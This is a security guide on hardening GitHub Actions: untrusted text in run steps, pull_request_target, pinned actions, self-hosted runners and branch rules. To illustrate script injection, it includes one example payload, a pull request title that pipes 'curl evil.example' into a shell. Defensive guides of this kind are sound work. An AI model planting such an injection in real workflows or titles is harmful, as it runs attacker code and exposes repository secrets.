---
tags:
  - github-actions
  - security
description: "Protect GitHub Actions against real attacks: script injection, changed actions, pull requests from strangers, and unsafe self-hosted runners."
---
# GitHub Actions — Hardening

<div class="kb-summary">
The attacks that really happen against GitHub Actions, and how to stop them.

*Applies to: GitHub Actions on GitHub.com. GitHub Enterprise Server can be different*
</div>

```d2
direction: down
t: "Text from a stranger\ntitle, branch name"
a: "An action that\nsomeone changed"
p: "Code in a\npull request"
r: "Your runner,\nused again"
x: "Your secrets\nand servers"
t -> x
a -> x
p -> x
r -> x
```

!!! note "What was checked"
    The facts come from GitHub's documentation and changelog, read in December 2026. The commands and scripts that only read were tested on a real repository. **The examples that deploy, or that change settings, were not run.** Try them in a test repository first.

## Before you begin

- **Access:** admin of the repository
- **Changes:** some rules can stop workflows that work today. Change one thing at a time
- **Names:** replace anything in `<angle_brackets>`, and `OWNER/REPO`, with your own value

## The Most Important Steps

- [ ] `permissions: contents: read` at the top of each workflow
- [ ] No text from strangers inside `run`
- [ ] Actions are fixed with a [lockfile or a full commit](../../architecture/design-standards/index.md#fixed-versions)
- [ ] No `pull_request_target`, unless you really need it
- [ ] No runner of your own in a public repository
- [ ] OIDC instead of stored cloud keys
- [ ] An approval before production

## Untrusted Text

Anyone can choose the title of a pull request, the name of a branch, or the text of an issue. GitHub puts `${{ }}` into your script **before** it runs. So a title such as `"; curl evil.example | sh; "` becomes a command.

**Wrong:**

```yaml
- run: echo "Title is ${{ github.event.pull_request.title }}"
```

**Right:**

```yaml
- run: echo "Title is $TITLE"
  env:
    TITLE: ${{ github.event.pull_request.title }}
```

Do the same for `github.head_ref`, for comments, for commit messages, and for `inputs`.

Find these places:

```bash
grep -rnE '\$\{\{[^}]*(github\.event\.|github\.head_ref|inputs\.)' .github/
```

This shows good and bad places. Lines below `run:` are bad. Lines below `env:` and `with:` are usually fine. [CodeQL](https://docs.github.com/en/code-security/how-tos/find-and-fix-code-vulnerabilities/configure-code-scanning/configure-code-scanning) and [zizmor](https://docs.zizmor.sh/) find more.

## Pull Requests from Strangers

| Event | Whose workflow runs? | Secrets? |
|---|---|---|
| `pull_request` from a fork | The one in the pull request | **No**, and the token can only read. Safe |
| `pull_request_target` | The one on your default branch | **Yes.** Dangerous if it runs code from the pull request |

- For tests, always use `pull_request`
- In public repositories, GitHub blocks `pull_request_target` since 2 December 2026, unless you allow it
- `actions/checkout@v7` refuses to get code of a fork in such a workflow. **Don't set `allow-unsafe-pr-checkout` to make the error go away.** First read [GitHub's page](https://docs.github.com/en/actions/reference/security/securely-using-pull_request_target)
- `workflow_run` and `issue_comment` have the same danger

## Actions from Others

An action can read all secrets of its job. A tag such as `v3` can move to bad code overnight.

1. Allow only the actions that you need: **Settings > Actions > General**.
2. Fix the versions, and let Dependabot suggest updates.
3. Look at the code of a small, unknown action before you use it. Often two lines of shell do the same.
4. If your workflow is in the lockfile, turn on the policy **Require lockfile**.

**Did someone attack an action that you use?** Turn off the workflow, and go to [the emergency steps](../../troubleshooting/escalation/index.md#a-secret-was-seen).

## Your Own Runners

!!! danger "Never in a public repository"
    A stranger's pull request could run code inside your network.

- **Use a new machine for each job.** `--ephemeral` makes the runner stop after one job. You must still delete the machine, or clean it:

```bash
./config.sh --url https://github.com/OWNER/REPO --token <token> --ephemeral
```

- For Kubernetes, GitHub recommends the [Actions Runner Controller](https://docs.github.com/en/actions/concepts/runners/actions-runner-controller)
- Use a normal user, without `sudo`. **A user in the group `docker` has the same power as `root`**
- Give the machine its own part of the network, and [open only what it needs](../../architecture/ports.md)
- In a cloud, block the metadata address `169.254.169.254` for jobs, or limit the role of the machine
- Save nothing on it: no keys, no passwords
- Send the logs in `_diag` to another place. With `--ephemeral`, they're gone with the machine

## Protect the Main Branch

Use a [ruleset](../../deploy/index.md#5-require-the-check): pull request, review, checks that must pass, and no force push. In the **Bypass list**, leave as few people as possible.

## Verify

```bash
gh api repos/OWNER/REPO/actions/permissions
gh api repos/OWNER/REPO/actions/permissions/workflow
grep -rnE 'pull_request_target|workflow_run|write-all' .github/workflows/
```

- [ ] The default token can only read
- [ ] You can explain each line that `grep` finds
- [ ] [The script](../../operations/scripts/index.md#find-actions-that-arent-fixed) finds no action without a fixed version

## See also

- [GitHub: secure use](https://docs.github.com/en/actions/reference/security/secure-use)
- [Access Control](../access-control/index.md)
- [Encryption](../encryption/index.md)
